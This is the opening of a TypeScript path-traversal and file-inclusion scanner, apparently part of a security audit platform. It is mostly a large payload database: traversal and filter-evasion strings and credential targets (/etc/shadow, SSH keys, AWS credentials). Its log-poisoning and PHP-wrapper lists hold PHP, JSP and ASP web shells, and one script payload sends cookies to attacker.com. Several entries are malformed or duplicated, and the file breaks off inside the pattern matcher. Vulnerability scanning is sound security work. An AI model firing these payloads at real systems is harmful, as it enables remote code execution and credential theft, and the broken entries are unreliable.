/**
 * Path Traversal / LFI / RFI Vulnerability Scanner
 * 
 * A comprehensive security scanner for detecting:
 * - Local File Inclusion (LFI)
 * - Remote File Inclusion (RFI)
 * - Path Traversal vulnerabilities
 * 
 * Features:
 * - 300+ payloads across multiple categories
 * - Context-aware payload selection (Unix vs Windows)
 * - Response pattern matching for successful traversal detection
 * - Time-based detection for blind LFI
 * - File content validation
 * - Recursive path testing
 * - Log poisoning detection vectors
 * - PHP wrapper exploitation testing
 * 
 * @author Enterprise Security Audit Platform
 * @version 1.0.0
 */

import { serve } from "bun";

// ============================================================================
// Types & Interfaces
// ============================================================================

/**
 * Payload category classification
 */
export enum PayloadCategory {
  BASIC_TRAVERSAL = 'basic_traversal',
  URL_ENCODED = 'url_encoded',
  DOUBLE_URL_ENCODED = 'double_url_encoded',
  NULL_BYTE = 'null_byte',
  UTF8_OVERLONG = 'utf8_overlong',
  WINDOWS_SPECIFIC = 'windows_specific',
  LFI_TO_RCE = 'lfi_to_rce',
  PHP_WRAPPERS = 'php_wrappers',
  COMMON_TARGETS = 'common_targets',
  LOG_POISONING = 'log_poisoning',
  ENCODING_BYPASS = 'encoding_bypass',
  FILTER_EVASION = 'filter_evasion'
}

/**
 * Target operating system type
 */
export enum TargetOS {
  UNIX = 'unix',
  WINDOWS = 'windows',
  UNKNOWN = 'unknown'
}

/**
 * Vulnerability severity levels
 */
export enum Severity {
  CRITICAL = 'critical',
  HIGH = 'high',
  MEDIUM = 'medium',
  LOW = 'low',
  INFO = 'info'
}

/**
 * Scan result for a single payload test
 */
export interface PayloadResult {
  payload: string;
  category: PayloadCategory;
  vulnerable: boolean;
  confidence: number; // 0.0 to 1.0
  evidence?: string;
  responseCode?: number;
  responseSize?: number;
  responseTime?: number;
  matchedPattern?: string;
}

/**
 * Complete scan results
 */
export interface ScanResult {
  target: string;
  timestamp: string;
  totalPayloadsTested: number;
  vulnerabilitiesFound: number;
  results: PayloadResult[];
  summary: ScanSummary;
  targetOS: TargetOS;
}

/**
 * Scan summary statistics
 */
export interface ScanSummary {
  byCategory: Record<PayloadCategory, { tested: number; found: number }>;
  bySeverity: Record<Severity, number>;
  topVulnerabilities: PayloadResult[];
  scanDuration: number;
}

/**
 * Scanner configuration options
 */
export interface ScannerConfig {
  targetUrl: string;
  parameter?: string;
  method?: 'GET' | 'POST';
  headers?: Record<string, string>;
  body?: string;
  timeout?: number;
  concurrency?: number;
  maxDepth?: number;
  targetOS?: TargetOS;
  includeCategories?: PayloadCategory[];
  excludeCategories?: PayloadCategory[];
  enableTimeBasedDetection?: boolean;
  timeBasedThreshold?: number; // in milliseconds
  followRedirects?: boolean;
  customPatterns?: string[];
}

/**
 * Detected vulnerability information
 */
export interface Vulnerability {
  id: string;
  type: string;
  severity: Severity;
  title: string;
  description: string;
  payload: string;
  evidence: string;
  confidence: number;
  remediation: string;
  cveReferences: string[];
  owaspCategory: string;
}

// ============================================================================
// Payload Database (300+ Payloads)
// ============================================================================

/**
 * Comprehensive payload database organized by category
 */
class PayloadDatabase {
  private payloads: Map<PayloadCategory, string[]> = new Map();

  constructor() {
    this.initializePayloads();
  }

  /**
   * Initialize all payload categories
   */
  private initializePayloads(): void {
    this.initBasicTraversals();
    this.initUrlEncoded();
    this.initDoubleUrlEncoded();
    this.initNullByte();
    this.initUtf8Overlong();
    this.initWindowsSpecific();
    this.initLfiToRce();
    this.initPhpWrappers();
    this.initCommonTargets();
    this.initLogPoisoning();
    this.initEncodingBypass();
    this.initFilterEvasion();
  }

  /**
   * Basic traversal sequences
   */
  private initBasicTraversals(): void {
    this.payloads.set(PayloadCategory.BASIC_TRAVERSAL, [
      // Standard traversals
      '../',
      '..\\',
      './',
      '.\\',
      '../..',
      '..\\..\\',
      '../../',
      '..\\..\\..\\',
      '../../../',
      '..\\..\\..\\..\\',
      '../../../../',
      '../../../../../../',
      '../../../../../../../../../../',
      '../../../../../../../../../../../',
      '../../../../../../../../../../../../',
      // Variations with slashes
      '..../',
      '....//',
      '..././',
      '....\\',
      '....\\\\',
      '...\\.\\',
      // Dot variations
      '....//',
      '..////',
      '.../////',
      '..//..//',
      '..//..//..//',
      './.././../',
      './/..//',
      './/..//..//',
      // Empty variations
      '....//',
      '..././',
      '..../',
      '....\\',
      // Mixed separators
      '..\/',
      '/..',
      '/../',
      '/..;/',
      '/..../',
      '/.../',
      // Extra dots
      '....//',
      '.....//',
      // Path normalization bypass
      '//..//',
      '///..///',
      '/./..//',
      '/.././../',
      // Current directory tricks
      '././',
      './././',
      '././../',
      '././..//',
      // Backslash variants
      '..\\',
      '..\\..\\',
      '..\\..\\..\\',
      '..\\..\\..\\..\\',
      '..\\..\\..\\..\\..\\',
      // Forward-backward mix
      '..\\/..\\/',
      '..//..\\',
      '..\\//..',
      // Double slash tricks
      '..//',
      '..\\\\',
      '...//',
      '...\\\\',
      // Slash encoding tricks
      '%2f',
      '%5c',
      '/',
      '\\',
    ]);
  }

  /**
   * Single URL-encoded payloads
   */
  private initUrlEncoded(): void {
    this.payloads.set(PayloadCategory.URL_ENCODED, [
      // Basic encoded
      '%2e%2e%2f',
      '%2e%2e/',
      '..%2f',
      '%2e%2e%5c',
      '%2e%2e\\',
      '..%5c',
      '%2e%2e%252f',
      '%252e%252e%252f',
      '%252e%252e%255c',
      // Partial encoding
      '%2e%2e/',
      '.%2e/',
      '.%2e%2f',
      '%2e./%2e%2f',
      '..%2f%2e%2e%2f',
      '..%5c..%5c',
      // Encoded dot
      '%2e.',
      '.%2e',
      '%2e%2e',
      // Encoded slash
      '%2f',
      '%5c',
      // Mixed encoding
      '%2e%2e/%2e%2e/',
      '..%2f..%2f',
      '%2e%2e/%2f',
      '%2f%2e%2e/',
      // Case variation
      '%2E%2E%2F',
      '%2E%2E%5C',
      '%2E%2E/',
      // Full path encoded
      '%2e%2e%2f%2e%2e%2f',
      '%2e%2e%2f%2e%2e%2f%2e%2e%2f',
      '%2e%2e%5c%2e%2e%5c',
      '%2e%2e%5c%2e%2e%5c%2e%2e%5c',
      // Slash-only encoding
      '..%2f..%2f..%2f',
      '..%5c..%5c..%5c',
      // Dot-slash combinations
      '.%2f',
      '.%5c',
      '%2f.',
      '%5c.',
      // Triple encoded elements
      '%252e%252e%2f',
      '%2e%252e%252f',
      '%252e%2e%252f',
    ]);
  }

  /**
   * Double URL-encoded payloads (bypass some filters)
   */
  private initDoubleUrlEncoded(): void {
    this.payloads.set(PayloadCategory.DOUBLE_URL_ENCODED, [
      // Full double encoding
      '%252e%252e%252f',
      '%252e%252e%255c',
      '%252e%252e%252f%252e%252e%252f',
      '%252e%252e%255c%252e%252e%255c',
      // Mixed double/single
      '%252e%252e%252f%2e%2e%2f',
      '%2e%2e%2f%252e%252e%252f',
      '%252e%252e/',
      '%252e%252e\\',
      // Triple encoding attempts
      '%25252e%25252e%25252f',
      '%25252e%25252e%252552c',
      // Overlong UTF-8 style double encoding
      '%c0%ae%c0%ae%c0%af',
      '%c0%ae%c0%ae/',
      '%c0%ae%c0%ae%5c',
      // Unicode encoding
      '%u002e%u002e%u002f',
      '%u002e%u002e%u005c',
      // 16-bit unicode
      '%uff0e%uff0e%uff0f',
      // Partial double encoding
      '%252e%2e%2f',
      '%2e%252e%2f',
      '%2e%2e%252f',
      // Complex mixed
      '%252e%252e%252f..%2f',
      '..%2f%252e%252e%252f',
      '%252e%252e/%2e%2e/',
      // Additional bypass techniques
      '%252e%252e%252f%252e%252e%252f%252e%252e%252f',
      '%252e%252e%255c%252e%252e%255c%252e%252e%255c',
      '..%255c..%255c',
      '..%252f..%252f',
    ]);
  }

  /**
   * Null byte injection payloads
   */
  private initNullByte(): void {
    this.payloads.set(PayloadCategory.NULL_BYTE, [
      // Basic null bytes
      '%00',
      '%0000',
      '%00../',
      '../%00',
      '..%00/',
      '..%00%00/',
      '%00%00../',
      // Null byte with path
      '../etc/passwd%00',
      '../etc/passwd%00.jpg',
      '../etc/passwd%00.php',
      '../etc/passwd%00.html',
      '../etc/passwd%00.png',
      '../etc/passwd%00.gif',
      '../etc/passwd%00.txt',
      // Null byte with extensions
      '%00.php',
      '%00.jsp',
      '%00.asp',
      '%00.aspx',
      '%00.html',
      '%00.jpg',
      '%00.gif',
      '%00.png',
      '%00.txt',
      '%00.css',
      '%00.js',
      // Multiple null bytes
      '%00%00',
      '%00%00%00',
      '%00../%00',
      // Null with encoded
      '%2500',
      '%2500%2500',
      '%2500../',
      // Null byte truncation attacks
      '../../../etc/passwd%00',
      '..\\..\\..\\windows\\system32\\config\\sam%00',
      // Null in middle of path
      '/etc/pass%00wd',
      '/etc/%00passwd',
      // Combined with other techniques
      '%2e%2e%2f%00',
      '%2e%2e%5c%00',
      '%00%2e%2e%2f',
    ]);
  }

  /**
   * UTF-8 overlong encoding payloads
   */
  private initUtf8Overlong(): void {
    this.payloads.set(PayloadCategory.UTF8_OVERLONG, [
      // Overlong UTF-8 for ..
      '%c0%ae', // .
      '%c0%ae%c0%ae', // ..
      '%c0%ae%c0%ae%c0%af', // ../
      '%c0%ae%c0%ae/', // ../
      '%c0%ae%c0%ae%5c', // ..\
      '%c0%ae%c0%ae%c0%ac', // ..\
      // Alternative overlong encodings
      '%e0%80%ae', // . (3-byte)
      '%e0%80%ae%e0%80%ae', // .. (3-byte)
      '%e0%80%ae%e0%80%ae%e0%80%af', // ../ (3-byte)
      '%e0%80%ae%e0%80%ae/', // ../
      // 2-byte overlong for /
      '%c0%af', // /
      '%c0%ac', // \
      '%e0%80%af', // / (3-byte)
      '%e0%80%ac', // \ (3-byte)
      // Full paths with overlong
      '%c0%ae%c0%ae%c0%afetc%cpasswd',
      '%c0%ae%c0%ae%c0%afc0%aetc%cpasswd',
      '%c0%ae%c0%ae/%c0%ae%c0%ae/%c0%ae%c0%ae/etc/passwd',
      // Mixed valid/invalid UTF-8
      '%c0%ae..%2f',
      '..%c0%af',
      '%c0%ae.%c0%ae.%c0%af',
      // Invalid UTF-8 sequences
      '%ff', // Invalid byte
      '%fe%fe%ff%ff', // BOM-like
      '%80', // Continuation without start
      // Other encoding tricks
      '%f0%80%80%ae', // 4-byte overlong .
      '%f0%80%80%ae%f0%80%80%ae%f0%80%80%af', // 4-byte overlong ../
      // UCS-2 / UTF-16 style
      '%uff2e%uff2e%uff2f', // Fullwidth characters
      '%uff2e%uff2e%uff5c',
    ]);
  }

  /**
   * Windows-specific path traversal payloads
   */
  private initWindowsSpecific(): void {
    this.payloads.set(PayloadCategory.WINDOWS_SPECIFIC, [
      // Windows directory traversal
      '..\\..\\..\\..\\windows\\system32\\config\\sam',
      '..\\..\\..\\..\\winnt\\win.ini',
      '..\\..\\..\\..\\boot.ini',
      '..\\..\\..\\..\\windows\\repair\\sam',
      '..\\..\\..\\..\\windows\\system32\\drivers\\etc\\hosts',
      '..\\..\\..\\..\\windows\\system32\\inetsrv\\MetaBase.xml',
      '..\\..\\..\\..\\inetpub\\logs\\LogFiles',
      // UNC paths
      '\\\\localhost\\c$\\windows\\system32\\config\\sam',
      '\\\\127.0.0.1\\c$\\windows\\win.ini',
      '\\\\::1\\c$\\windows\\system32\\config\\SAM',
      // Drive letter absolute paths
      'C:\\windows\\system32\\config\\sam',
      'C:\\windows\\win.ini',
      'C:\\boot.ini',
      'C:\\windows\\system32\\drivers\\etc\\hosts',
      'C:\\windows\\repair\\sam',
      'C:\\Program Files\\Apache Group\\Apache2\\conf\\httpd.conf',
      // Relative with backslash
      '..\\..\\..\\..\\..\\..\\windows\\system32\\config\\sam',
      '..\\..\\..\\..\\..\\..\\winnt\\win.ini',
      // Forward slash on Windows (sometimes works)
      '../../../windows/system32/config/sam',
      '../../../windows/win.ini',
      '../../../boot.ini',
      '../../../windows/system32/drivers/etc/hosts',
      // Environment variable style
      '%SYSTEMROOT%\\win.ini',
      '%SYSTEMROOT%\\System32\\config\\SAM',
      '%WINDIR%\\win.ini',
      '%TEMP%\\..\\..\\windows\\win.ini',
      // Short names (8.3 format)
      '..\\..\\..\\..\\WINDOWS\\SYSTEM32\\CONFIG\\SAM',
      '..\\..\\..\\..\\WINNT\\WIN.INI',
      // Device paths
      '\\.\\..\\..\\windows\\system32\\config\\sam',
      '\\?\\C:\\windows\\system32\\config\\sam',
      // Mixed separators
      '..\\..\\..\\..\\windows/system32/config/sam',
      '..\\..\\..\\..\\windows\\system32\\drivers/etc/hosts',
      // URL encoded Windows paths
      '..%5c..%5c..%5c..%5cwindows%5csystem32%5cconfig%5csam',
      '..%5c..%5c..%5c..%5cwinnt%5cwin.ini',
      // Double backslash tricks
      '..\\\\..\\\\..\\\\..\\\\windows\\\\system32\\\\config\\\\sam',
      // Null terminated Windows paths
      '..\\..\\..\\..\\windows\\system32\\config\\sam%00.jpg',
      '..\\..\\..\\..\\winnt\\win.ini%00.html',
    ]);
  }

  /**
   * LFI to RCE (Remote Code Execution) payloads
   */
  private initLfiToRce(): void {
    this.payloads.set(PayloadCategory.LFI_TO_RCE, [
      // /proc/self/environ access
      '/proc/self/environ',
      '../../../proc/self/environ',
      '..%2f..%2f..%2fproc%2fself%2fenviron',
      '%2fproc%2fself%2fenviron',
      // /proc/self/cmdline
      '/proc/self/cmdline',
      '../../../proc/self/cmdline',
      // /proc/self/fd (file descriptors)
      '/proc/self/fd/0',
      '/proc/self/fd/1',
      '/proc/self/fd/2',
      '/proc/self/fd/3',
      '/proc/self/fd/4',
      '/proc/self/fd/5',
      '/proc/self/fd/6',
      '/proc/self/fd/7',
      '/proc/self/fd/8',
      '/proc/self/fd/9',
      '/proc/self/fd/10',
      // /proc/version
      '/proc/version',
      '../../../proc/version',
      // Log files that may contain injected code
      '/var/log/apache2/access.log',
      '/var/log/apache2/error.log',
      '/var/log/httpd/access_log',
      '/var/log/httpd/error_log',
      '/var/log/nginx/access.log',
      '/var/log/nginx/error.log',
      '/var/log/access.log',
      '/var/log/error.log',
      '/var/log/auth.log',
      '/var/log/authlog',
      '/var/log/secure',
      '/var/log/messages',
      '/var/log/syslog',
      '/var/log/maillog',
      // Mail logs (often contain user input)
      '/var/log/mail.log',
      '/var/log/maillog',
      '/var/log/exim4/mainlog',
      '/var/log/postfix.log',
      // FTP logs
      '/var/log/vsftpd.log',
      '/var/log/proftpd/proftpd.log',
      // SSH auth log
      '/var/log/auth.log',
      '/var/log/secure',
      '/var/log/btmp',
      // Temp files
      '/tmp/sess_',
      '/tmp/phpXXXXXX',
      '/var/tmp/sess_',
      // Session files patterns
      '/var/lib/php/sessions/sess_',
      '/var/lib/php5/sessions/sess_',
      '/tmp/sess_XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX',
      // Writable locations
      '/dev/shm/test',
      '/tmp/lfi_test',
      '/var/tmp/lfi_test',
      // Source code disclosure
      '/proc/self/root/etc/passwd',
      '/proc/1/root/etc/shadow',
      // PHP-specific
      '/proc/self/cgroup',
      '/proc/self/mounts',
      '/proc/self/maps',
      '/proc/self/status',
      '/proc/net/tcp',
      '/proc/net/udp',
    ]);
  }

  /**
   * PHP wrapper payloads for advanced LFI/RCE
   */
  private initPhpWrappers(): void {
    this.payloads.set(PayloadCategory.PHP_WRAPPERS, [
      // php://filter (base64 encode)
      'php://filter/read=convert.base64-encode/resource=index.php',
      'php://filter/read=convert.base64-encode/resource=../../../etc/passwd',
      'php://filter/resource=index.php',
      'php://filter/convert.base64-encode/resource=index.php',
      'php://filter/read=string.rot13/resource=index.php',
      'php://filter/read=string.toupper/resource=index.php',
      'php://filter/read=string.tolower/resource=index.php',
      // php://input (POST data injection)
      'php://input',
      'php://input?data=<?php system($_GET["cmd"]); ?>',
      // data:// wrapper
      'data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8+',
      'data://text/plain,<?php system($_GET["cmd"]); ?>',
      'data://text/plain;base64,PD9waHAgZWNobyBzaGVsbF9leGVjKCRfR0VUW2NtZF0pOyA/Pg==',
      'data:,<?php phpinfo(); ?>',
      // expect:// wrapper (requires expect extension)
      'expect://id',
      'expect://ls',
      'expect://whoami',
      'expect://cat /etc/passwd',
      // phar:// wrapper
      'phar:///path/to/file.phar/test.txt',
      'phar://test.phar/',
      // zip:// wrapper
      'zip:///path/to/file.zip#test.txt',
      'zip://test.zip#test.txt',
      // zlib:// wrapper
      'zlib:/path/to/compressed.file',
      'zlib:data://text/plain,<?php phpinfo(); ?>',
      'compress.zlib://data://text/plain,<?php phpinfo(); ?>',
      // glob:// wrapper
      'glob:///var/www/html/*.php',
      'glob:///etc/*',
      // Multiple filter chains
      'php://filter/read=convert.base64-encode|convert.base64-encode/resource=index.php',
      'php://filter/read=string.rot13|convert.base64-encode/resource=index.php',
      // Iconv filter chains
      'php://filter/read=iconv.UTF-8.UTF-7/resource=index.php',
      'php://filter/read=iconv.US-ASCII.UTF-16/resource=index.php',
      // Deprecated wrappers (may still work)
      'php://stdin',
      'php://stdout',
      'php://stderr',
      'php://memory',
      'php://temp',
      // Compressed wrappers
      'compress.bzip2://data://text/plain,<?php phpinfo(); ?>',
      'compress.bzip2://test.bz2',
      // Custom filter combinations
      'php://filter/read=mcrypt.des-ede3-cfb/resource=index.php',
      'php://filter/read=dechunk/resource=index.php',
      'php://filter/read=quoted-printable-encode/resource=index.php',
    ]);
  }

  /**
   * Common target files for Unix systems
   */
  private initCommonTargets(): void {
    this.payloads.set(PayloadCategory.COMMON_TARGETS, [
      // Linux/Unix system files
      '/etc/passwd',
      '/etc/shadow',
      '/etc/hosts',
      '/etc/resolv.conf',
      '/etc/hostname',
      '/etc/issue',
      '/etc/motd',
      '/etc/fstab',
      '/etc/group',
      '/etc/gshadow',
      '/etc/networks',
      '/etc/protocols',
      '/etc/services',
      '/etc/sysctl.conf',
      '/etc/crontab',
      // Apache/Nginx configs
      '/etc/apache2/apache2.conf',
      '/etc/apache2/sites-enabled/000-default.conf',
      '/etc/httpd/conf/httpd.conf',
      '/etc/nginx/nginx.conf',
      '/etc/nginx/sites-enabled/default',
      // Web root relative targets
      '../../../etc/passwd',
      '../../../etc/shadow',
      '../../../etc/hosts',
      '../../../etc/resolv.conf',
      '../../../../etc/passwd',
      '../../../../etc/shadow',
      '../../../../etc/hosts',
      '../../../../../etc/passwd',
      '../../../../../etc/shadow',
      '../../../../../etc/hosts',
      // Application config files
      '/var/www/html/config.php',
      '/var/www/html/config.yml',
      '/var/www/html/config.yaml',
      '/var/www/html/.env',
      '/var/www/html/.htaccess',
      '/var/www/html/web.config',
      '/var/www/html/wp-config.php',
      '/var/www/html/configuration.php',
      '/var/www/html/includes/config.php',
      '/var/www/html/admin/config.php',
      '/var/www/html/app/config/database.yml',
      '/var/www/html/application/config/database.php',
      '/var/www/html/app/settings.json',
      // Database configs
      '/var/www/html/db.php',
      '/var/www/html/database.php',
      '/var/www/html/connection.php',
      '/var/www/html/sql/config.sql',
      // SSH keys
      '/root/.ssh/id_rsa',
      '/root/.ssh/id_dsa',
      '/root/.ssh/authorized_keys',
      '/home/*/.ssh/id_rsa',
      '/home/*/.ssh/id_dsa',
      // History files
      '/root/.bash_history',
      '/root/.mysql_history',
      '/home/*/.bash_history',
      // Web server specific
      '/var/log/apache2/access.log',
      '/var/log/apache2/error.log',
      '/usr/local/apache2/logs/access_log',
      '/usr/local/apache2/logs/error_log',
      // SSL certificates
      '/etc/ssl/private/server.key',
      '/etc/ssl/certs/ca-certificates.crt',
      // AWS credentials
      '/root/.aws/credentials',
      '/home/*/.aws/credentials',
      // Docker
      '/var/run/docker.sock',
      // Git
      '/var/www/html/.git/config',
      '/var/www/html/.git/HEAD',
      // SVN
      '/var/www/html/.svn/entries',
      // Mercurial
      '/var/www/html/.hg/hgrc',
    ]);
  }

  /**
   * Log poisoning attack payloads
   */
  private initLogPoisoning(): void {
    this.payloads.set(PayloadCategory.LOG_POISONING, [
      // User-Agent injection vectors
      '<?php system($_GET["cmd"]); ?>',
      '<?php eval($_GET["cmd"]); ?>',
      '<?php echo shell_exec($_GET["cmd"]); ?>',
      '<?=`$_GET[cmd]`;?>',
      '<?=$_GET[cmd]();?>',
      '<script>document.location="http://attacker.com/?c="+document.cookie</script>',
      // Referer injection vectors
      '<?php system($_GET["cmd"]); ?>',
      '<?php passthru($_GET["cmd"]); ?>',
      '<?php exec($_GET["cmd"]); ?>',
      '<?php popen($_GET["cmd"],"r"); ?>',
      '<?php pcntl_exec("/bin/bash", ["-c", $_GET["cmd"]]); ?>',
      // X-Forwarded-For injection
      '<?php system($_GET["cmd"]); ?>',
      '<?php assert($_GET["cmd"]); ?>',
      '<?php preg_replace("/(.*)/e", $_GET["cmd"], ""); ?>',
      '<?php call_user_func($_GET["func"], $_GET["args"]); ?>',
      // Custom header injection
      '<?php system($_GET["cmd"]); ?>',
      '<?php echo exec($_GET["cmd"]); ?>',
      '<?php $f=fopen($_GET[f],"w");fwrite($f,$_GET[c]);fclose($f);?>',
      // Cookie-based injection
      '<?php system($_GET["cmd"]); ?>',
      '<?php file_put_contents($_GET[f],$_GET[c]);?>',
      // POST data injection for php://input
      '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
      // Multi-line payloads
      '<?php\nsystem($_GET["cmd"]);\n?>',
      '<?php /* */ system($_GET["cmd"]); /* */ ?>',
      // Base64 encoded payloads
      'PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8+',
      // Various function calls
      '<?php system("id"); ?>',
      '<?php echo `id`; ?>',
      '<?php passthru("id"); ?>',
      '<?php shell_exec("id"); ?>',
      '<?php exec("id", $output); echo implode("\\n", $output); ?>',
      '<?php print_r(scandir(".")); ?>',
      '<?php highlight_file(__FILE__); ?>',
      '<?php show_source(__FILE__); ?>',
      '<?php phpinfo(); ?>',
      // JSP equivalents (for Java servers)
      '<%=new java.util.Scanner(Runtime.getRuntime().exec(request.getParameter("cmd")).getInputStream()).useDelimiter("\\A").next()%>',
      '<%@ page import="java.io.*" %><% Process p = Runtime.getRuntime().exec(request.getParameter("cmd")); %>',
      // ASP.NET equivalents
      '<%@ Page Language="JScript" %><%eval(Request.Item["cmd"],"unsafe");%>',
      '<script language="JScript" runat="server">eval(Request.Item["cmd"])</script>',
    ]);
  }

  /**
   * Encoding bypass payloads
   */
  private initEncodingBypass(): void {
    this.payloads.set(PayloadCategory.ENCODING_BYPASS, [
      // HTML entity encoding
      '&#46;&#46;&#47;',
      '&#46;&#46;&#92;',
      '&##46;&##46;&##47;',
      '&##x2e;&##x2e;&##x2f;',
      '&#056;&#056;&#047;',
      // Hex encoding
      '\x2e\x2e\x2f',
      '\x2e\x2e\x5c',
      '\x2e\x2e/\x2e\x2e/',
      // Octal encoding (using hex equivalents)
      '\\056\\056\\057',
      '\\056\\056\\134',
      // Unicode escapes
      '\u002e\u002e\u002f',
      '\u002e\u002e\u005c',
      '\u005c\u005c\u005c',
      // Full-width Unicode
      '\uff2e\uff2e\uff2f',
      '\uff0e\uff0e\uff0f',
      // Greek letters (visual similarity)
      '\u039e\u039e\u039f',
      // Cyrillic lookalikes
      '\u0435\u0442\u0441',
      // Mixed case
      '..%2F',
      '..%2f',
      '..%5C',
      '..%5c',
      // Double URL encoding with case
      '%252E%252E%252F',
      '%252e%252e%252f',
      // 4-byte UTF-8
      '\xf0\x9d\x84\x9e\xf0\x9d\x84\x9e\xf0\x9d\x84\x9f',
      // BOM + path
      '\xef\xbb\xbf../',
      // Tab/newline injection
      '..\t/\t',
      '..\n/\n',
      '..\r/\r',
      // Space injection
      '.. /',
      '.. / .. /',
      '..  /',
      // Semicolon separator
      '..;/..;/..;/etc/passwd',
      '..;/..;/..;/etc/shadow',
      // Question mark (some servers treat as separator)
      '..?/..?/..?/etc/passwd',
      // Hash/pound
      '..#/..#/',
      // At sign
      '..@/..@/',
      // Exclamation point
      '!/!/',
      // Tilde
      '~/~/~',
      // Plus signs
      '..+/..+/..+/etc/passwd',
      // Pipe character
      '..|/..|/',
      // Comma separated
      '..', '..',
      // Parentheses
      '..(..)/..(..)/',
      // Brackets
      '..[..]/..[..]/',
      // Curly braces
      '..{..}/..{..}/',
      // Angle brackets
      '..<>..<>/',
      // Quote variations
      "..'/'",
      '..".."',
      '`../`',
      // Backtick
      '`../`../`',
      // Percent variations
      '%252e%252e%252f',
      '%252e%252e%255c',
      '%c0%ae%c0%ae%c0%af',
      '%e0%80%ae%e0%80%ae%e0%80%af',
    ]);
  }

  /**
   * Filter evasion payloads
   */
  private initFilterEvasion(): void {
    this.payloads.set(PayloadCategory.FILTER_EVASION, [
      // Dot-star-dot pattern (bypasses .. filters)
      '....//',
      '....//....//....//etc/passwd',
      '..././..././..././etc/passwd',
      'abc/../abc/../etc/passwd',
      'foo/../foo/../etc/passwd',
      'public/../public/../etc/passwd',
      'images/../images/../etc/passwd',
      'css/../css/../etc/passwd',
      'js/../js/../etc/passwd',
      // Double URL encoding
      '%252e%252e%252f',
      '%252e%252e%255c',
      // Case manipulation
      '../',
      '../',
      '../',
      '..\\',
      '..\\',
      // Null byte truncation
      '../etc/passwd%00',
      '../etc/passwd%00.jpg',
      '../etc/passwd%00.php',
      '../etc/passwd%00.html',
      '../etc/passwd%00.png',
      // Path length limits
      // Very long traversal chain
      '../../../../../../../../../../../../../../../../../../../../etc/passwd',
      '../../../../../../../../../../../../../../../../../../../../../../etc/passwd',
      // Absolute path bypass
      '/etc/passwd',
      '/etc/shadow',
      '/etc/hosts',
      // Protocol handlers
      'file:///etc/passwd',
      'file://localhost/etc/passwd',
      'file://127.0.0.1/etc/passwd',
      // PHP-specific bypasses
      'php://filter/convert.base64-encode/resource=/etc/passwd',
      'php://filter/read=convert.base64-encode/resource=./....//....//etc/passwd',
      // Wrapper combination
      'php://filter/string.rot13/resource=index.php',
      'php://filter/string.toupper/resource=index.php',
      // Parameter pollution
      'file=/etc/passwd&file=.js',
      'file=shell.jpg&file=/etc/passwd',
      'page=../../../etc/passwd&page=index',
      // Array bypass
      'file[]=../etc/passwd',
      'file[0]=../file[1]=../file[2]=etc/file[3]=passwd',
      // Semicolon termination
      '../etc/passwd;.js',
      '../etc/passwd;.html',
      // Newline injection
      '../etc/passwd\n.js',
      '../etc/passwd\r\n.html',
      // Carriage return
      '../etc/passwd\r.js',
      // Tab injection
      '../etc/passwd\t.js',
      // Fragment identifier
      '../etc/passwd#.js',
      '../etc/passwd#.html',
      // Query string trick
      '../etc/passwd?.js',
      '../etc/passwd?x=.html',
      // Hash trick
      '../etc/passwd#.jpg',
      // Extension pre-pending
      '.js/../etc/passwd',
      '.css/../etc/passwd',
      '.html/../etc/passwd',
      // Fake parameter
      '?x=../etc/passwd',
      '#x=../etc/passwd',
      // Double parameters
      'file=upload.jpg&file=../etc/passwd',
      // JSON-style
      '{"file":"../etc/passwd"}',
      // XML-style
      '<file>../etc/passwd</file>',
      // Base64 path
      base64_encode('../etc/passwd'),
      // Reverse string
      'dsap/tce/../../..',
      // ROT13
      '/rpg/shcff',
    ]);
  }

  /**
   * Get payloads by category
   */
  getByCategory(category: PayloadCategory): string[] {
    return this.payloads.get(category) || [];
  }

  /**
   * Get all payloads
   */
  getAll(): Map<PayloadCategory, string[]> {
    return this.payloads;
  }

  /**
   * Get total payload count
   */
  getTotalCount(): number {
    let count = 0;
    for (const payloads of this.payloads.values()) {
      count += payloads.length;
    }
    return count;
  }

  /**
   * Get payloads filtered by categories
   */
  getFiltered(includeCategories?: PayloadCategory[], excludeCategories?: PayloadCategory[]): Map<PayloadCategory, string[]> {
    const result = new Map<PayloadCategory, string[]>();
    
    for (const [category, payloads] of this.payloads) {
      if (excludeCategories && excludeCategories.includes(category)) {
        continue;
      }
      if (!includeCategories || includeCategories.includes(category)) {
        result.set(category, payloads);
      }
    }
    
    return result;
  }
}

// Helper function for filter evasion
function base64_encode(str: string): string {
  return Buffer.from(str).toString('base64');
}

// ============================================================================
// Pattern Matching Engine
// ============================================================================

/**
 * Response pattern matching for detecting successful path traversal
 */
class PatternMatcher {
  private unixFilePatterns: Map<string, RegExp[]> = new Map();
  private windowsFilePatterns: Map<string, RegExp[]> = new Map();
  private errorPatterns: RegExp[];

  constructor() {
    this.initializePatterns();
  }

  /**
   * Initialize file content patterns
   */
  private initializePatterns(): void {
    // Unix/Linux file patterns
    this.unixFilePatterns.set('/etc/passwd', [
      /root:.*:0:0:/,
      /bin:(?!.*cache)/,
      /daemon:.*:1:1:/,
      /nobody:.*:.*:.*:/,
      /www-data:.*:.*:.*:/,
      /sshd:.*:.*:.*:/,
      /mysql:.*:.*:.*:/,
      /postgres:.*:.*:.*:/,
      /x:\d+:\d+:/,
    ]);

    this.unixFilePatterns.set('/etc/shadow', [
      /root:\$[0-9a-zA-Z\$\.]{20,}:/,
      /\$1\$/,
      /\$5\$/,
      /\$6\$/,
      /\$y\$/,
      /^[^:]+:\$[0-9a-zA-Z\$\.]/,
    ]);

    this.unixFilePatterns.set('/etc/hosts', [
      /127\.0\.0\.1\s+localhost/,
      /::1\s+localhost/,
      /255\.255\.255\.255/,
      /broadcasthost/,
    ]);

    this.unixFilePatterns.set('/etc/resolv.conf', [
      /nameserver\s+\d+\.\d+\.\d+\.\d+/,
      /nameserver\s+[a-zA-Z0-9.-]+/,
      /search\s+.+/,
      /domain\s+.+/,
    ]);

    this.unixFilePatterns.set('/etc/hostname', [
      /^[a-zA-Z0-9][a-zA-Z0-9.-]*$/,
    ]);

    this.unixFilePatterns.set('/proc/version', [
      /Linux version \d+\.\d+\.\d+/,
      /gcc version/,
      /[Uu]buntu|[Dd]ebian|[Cc]ent[Oo][Ss]|[Rr]ed\s*[Hh]at|[Ff]edora|[Aa]rch/,
    ]);

    this.unixFilePatterns.set('/proc/self/environ', [
      /PATH=/,
      /HOME=/,
      /USER=/,
      /LANG=/,
